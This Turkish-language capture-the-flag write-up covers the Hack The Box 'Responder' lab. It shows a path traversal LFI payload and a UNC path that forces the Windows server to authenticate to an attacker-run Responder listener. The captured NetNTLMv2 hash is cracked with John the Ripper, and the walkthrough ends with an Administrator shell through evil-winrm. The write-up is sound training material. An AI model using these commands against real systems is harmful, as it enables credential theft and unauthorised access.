---
description: "Bir Windows web uygulamasındaki LFI, sunucuyu Responder’a SMB bağlantısı kurmaya zorluyor; sızan NetNTLMv2 hash’i kırılınca WinRM girişi veriyor."
---

## Tamamlama kanıtı

![Hack The Box Responder tamamlama kanıtı](../../assets/imported/htb-responder/01-completion-proof.png)

## Genel bakış

Responder; web parametresi analizi, Local File Inclusion (LFI), Windows ağ kimlik doğrulaması, NetNTLMv2 parola kurtarma ve WinRM üzerinden uzaktan erişime odaklanan, Very Easy zorluktaki bir Hack The Box Starting Point makinesi.

## Amaç

Amaç; web uygulamasını incelemek, laboratuvardaki dinleyiciye bir kimlik doğrulama isteği tetiklemek, yakalanan challenge/response’tan hesabın parolasını kurtarmak ve bayrağı almak için Windows host’una erişmekti.

## Kapsam

Tüm çalışma yetkili Hack The Box Starting Point hedefiyle sınırlıydı. Kişisel VPN ve hedef IP adresleri, yakalanan kimlik doğrulama verileri, kimlik bilgileri ve bayrak ekran görüntülerinde gizlendi ve metinde yer almıyor.

## Keşif

Aktif laboratuvar hedefinin sunduğu servisleri belirlemek için tüm TCP portlarını taradım:

```bash
nmap -Pn -p- -T4 --min-rate 2000 <target-ip>
```

Tarama 80. portta HTTP, 5985. portta WinRM ve 7680. portta ek bir servis buldu. HTTP, sayfa parametresini incelemenin giriş noktasıydı; WinRM ise daha sonra uzaktan shell erişimi sağladı.

![Bulunan servisleri gösteren tam TCP port taraması](../../assets/imported/htb-responder/00-full-port-scan.png)

## İnceleme süreci

### 1. Laboratuvar host adını çözümleme

Hedefi IP ile açmak `unika.htb` adresine bir yönlendirme döndürdü. Bu host adını `/etc/hosts` dosyasında güncel laboratuvar hedefine eşledim ve siteyi host adıyla yükledim. Tarayıcı ekran görüntüsü, beni yerel host eşlemesini kontrol etmeye yönelten ilk çözümleme sorununu gösteriyor.

![Host adı çözümleme sorununu gösteren tarayıcı](../../assets/imported/htb-responder/01-domain-resolution.png)

### 2. Uygulamayı ve girdi parametresini belirleme

Yanıt başlıklarını `curl` ile inceledim:

```bash
curl -I http://<target-ip>/
```

Yanıt başlıkları Windows üzerinde PHP çalıştıran Apache’yi ortaya koydu. URL, sayfa içeriğini seçmek için bir `page` parametresi kullanıyordu. Bu değer hangi içeriğin yükleneceğini kontrol ettiğinden, güvenli biçimde kısıtlanıp kısıtlanmadığını inceledim.

![Web yığınını tanımlayan HTTP yanıt başlıkları](../../assets/imported/htb-responder/02-technology-identification.png)

### 3. Local file inclusion denemesi

Bir Windows dizin geçişi (path traversal) dizisi vererek `page` parametresinin hedeflenen web dizininin dışındaki yerel bir dosyaya erişip erişemeyeceğini test ettim:

```text
http://unika.htb/index.php?page=../../../../../../../../windows/system32/drivers/etc/hosts
```

Yanıt Windows `hosts` dosyasını gösterdi ve PHP uyarıları uygulamanın include işlemine atıfta bulundu. Bu, `page` üzerinden dizin geçişinin sunucuya hedeflenen sayfa içeriği dışındaki yerel bir dosyayı okutabildiğini doğruladı.

![page parametresi üzerinden dönen yerel Windows hosts dosyası](../../assets/imported/htb-responder/03-lfi-hosts-file.png)

### 4. Kimlik doğrulama alışverişini yakalama

Ardından VPN arayüzüme işaret eden UNC tarzı bir ağ yolu verdim:

```text
http://unika.htb/index.php?page=//<vpn-ip>/somefile
```

Dosya adı bir yer tutucuydu; testin amacı Windows sunucusunun uzak bir SMB yoluna erişmeye çalışmasını sağlamaktı. Responder’ı HTB VPN arayüzünde başlattım:

```bash
sudo responder -I tun0
```

Responder `tun0` üzerinde dinlediğini bildirdi. Sayfa isteği hedefin bir kimlik doğrulama alışverişi başlatmasına neden oldu ve Responder bunu günlüklerine kaydetti. Aşağıdaki ekran görüntüsü isteği ve dinleyici bağlamını gösteriyor; hassas adresler gizlendi.

![Responder dinleyicisine ulaşan uzak include denemesi](../../assets/imported/htb-responder/04-rfi-responder-trigger.png)

### 5. John the Ripper ile parolayı kurtarma

Yakalanan değer düz metin bir parola değil, bir NetNTLMv2 challenge/response’uydu. Aday parolaları denemek için hazır gelen `rockyou` kelime listesini John the Ripper ile kullandım:

```bash
sudo gzip -dk /usr/share/wordlists/rockyou.txt.gz
john --wordlist=/usr/share/wordlists/rockyou.txt \
  /usr/share/responder/logs/SMB-NTLMv2-SSP-<target-ip>.txt
```

John yakalanan NetNTLMv2 challenge/response’unu yükledi ve `Administrator` hesabı için eşleşen bir aday parola buldu. Ekran görüntüsü başarılı kırmayı gösteriyor; hash, parola ve adresler gizlendi.

![Responder yakalaması ve John the Ripper sonucu](../../assets/imported/htb-responder/05-responder-capture-and-john.png)

### 6. WinRM ile bağlanma ve bayrağı bulma

Servis taraması TCP 5985’te WinRM gösteriyordu. Kurtarılan hesap bilgileriyle Evil-WinRM kullandım:

```bash
evil-winrm -i <target-ip> -u Administrator -p <recovered-password>
```

Başarılı bağlantı PowerShell tarzı bir uzak shell açtı. `mike` kullanıcısının masaüstüne gittim, içeriğini listeledim ve `flag.txt` dosyasını okudum:

```powershell
cd C:\Users\mike\Desktop
dir
type flag.txt
```

![Başarılı Evil-WinRM oturumu](../../assets/imported/htb-responder/07-evil-winrm-session.png)

Terminal kanıtı dosyanın okunduğunu gösteriyor. Kullanıcı adları, komut satırındaki kimlik bilgileri ve bayrak değeri ekran görüntülerinde gizlendi ve burada tekrarlanmıyor.

![Uzak Windows shell’inden bayrak dosyasını okuma](../../assets/imported/htb-responder/06-flag-proof.png)

## Teknik analiz

Temel sorun güvensiz bir dosya dahil etme (include) parametresiydi. Uygulama kullanıcının kontrol ettiği `page` değerini kabul ediyor ve yolu yeterince kısıtlamadan PHP’nin include mantığına aktarıyordu. Dizin geçişi yerel dosya erişimine (LFI) izin verdi. Bir UNC yolu, Windows host’unun uzak bir kaynağa erişmeye çalışmasına neden oldu; bu da Responder dinleyicisine bir NTLM kimlik doğrulama alışverişiyle sonuçlandı.

Responder düz metin parolayı doğrudan kurtarmadı. Windows kimlik doğrulama protokolünün ürettiği challenge/response’u yakaladı. John the Ripper ise beklenen yanıtı hesaplayıp yakalanan değerle karşılaştırarak kelime listesindeki adayları denedi.

## Çıkarılan dersler

- Dosya veya şablon yüklemeyi kontrol eden URL parametrelerini inceleyin.
- Dizin geçişini dikkatle test edin ve uygulama uyarılarını faydalı kanıt olarak yorumlayın.
- LFI, RFI ve uzak kimlik doğrulama yan etkisi arasındaki farkı anlayın.
- Responder gibi ağ dinleyicilerini çalıştırırken doğru VPN arayüzünü seçin.
- Uygun uzaktan erişim aracını seçmek için servis keşfini kullanın; 5985’teki WinRM, RDP yerine Evil-WinRM’e yönlendirdi.

## Sonuç

Responder görevi başarıyla tamamlandı. Tamamlama kanıtı bu writeup’ın başında yer alıyor; ardından kanıtlar incelemenin yapıldığı sırayla geliyor.
